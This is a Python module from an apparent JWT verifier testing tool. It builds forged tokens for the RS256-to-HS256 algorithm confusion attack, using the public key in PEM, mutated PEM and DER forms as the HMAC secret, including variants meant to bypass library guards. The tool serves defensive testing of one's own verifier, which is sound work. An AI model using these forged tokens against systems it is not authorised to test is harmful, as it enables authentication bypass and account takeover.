"""Attack: RS256 -> HS256 algorithm confusion.

If the server expects RS256 (asymmetric signature) but its code picks the
algorithm from the token header, an attacker can change the header to HS256 and
sign with HMAC using the server's PUBLIC KEY as the secret. The public key is
known, so no secret is needed: it is an authentication bypass. Several 2026 CVEs
(PyJWT, libjwt) are exactly this family.

clpip builds the token signed this way to check that YOUR verifier pins the
algorithm and rejects it. It needs the verifier's public key.
"""

from __future__ import annotations

from ..token import hmac_sign
from .base import Case, Context, register


def _der_from_pem(pem: bytes) -> bytes | None:
    """Re-serialize the PEM public key to DER (SubjectPublicKeyInfo).

    The DER form as an HMAC secret is one of the documented bypasses of PyJWT's
    anti-confusion guard (CVE-2026-48526). If the key cannot be loaded, returns
    None and the variant is skipped.
    """
    try:
        from cryptography.hazmat.primitives import serialization
        key = serialization.load_pem_public_key(pem)
        return key.public_bytes(
            serialization.Encoding.DER,
            serialization.PublicFormat.SubjectPublicKeyInfo,
        )
    except Exception:
        return None


@register("alg_confusion")
def generate(ctx: Context) -> list[Case]:
    if ctx.public_key_pem is None:
        # Without the public key the case cannot be built; skip instead of
        # failing, so the rest of the battery keeps running.
        return []

    cases: list[Case] = []
    pem = ctx.public_key_pem

    # 1) PEM as-is as the HMAC secret (the classic case; an old guard usually
    #    catches it, but it still works against verifiers with no guard).
    for alg in ("HS256", "HS384", "HS512"):
        header = {"alg": alg, "typ": "JWT"}
        token = hmac_sign(header, ctx.sample.payload, pem, alg)
        cases.append(Case(
            category="alg_confusion",
            name=f"alg_confusion/pem_{alg}",
            token=token,
            description=f"PEM public key used as the {alg} secret",
            cve="CVE-2026-44699 / CVE-2026-48526",
        ))

    # 2) Guard bypass: PEM mutations that some detectors do not recognize as an
    #    asymmetric key (spaces, CRLF, no trailing newline).
    mutations = {
        "no_trailing_newline": pem.rstrip(b"\n"),
        "crlf": pem.replace(b"\n", b"\r\n"),
        "leading_space": b" " + pem,
    }
    for label, secret in mutations.items():
        header = {"alg": "HS256", "typ": "JWT"}
        token = hmac_sign(header, ctx.sample.payload, secret, "HS256")
        cases.append(Case(
            category="alg_confusion",
            name=f"alg_confusion/pem_{label}_HS256",
            token=token,
            description=f"mutated PEM ({label}) as the HS256 secret (guard bypass)",
            cve="CVE-2026-48526",
        ))

    # 3) Guard bypass: the public key in DER form as the HMAC secret.
    der = _der_from_pem(pem)
    if der is not None:
        for alg in ("HS256", "HS384", "HS512"):
            header = {"alg": alg, "typ": "JWT"}
            token = hmac_sign(header, ctx.sample.payload, der, alg)
            cases.append(Case(
                category="alg_confusion",
                name=f"alg_confusion/der_{alg}",
                token=token,
                description=f"DER public key used as the {alg} secret (guard bypass)",
                cve="CVE-2026-48526",
            ))

    return cases
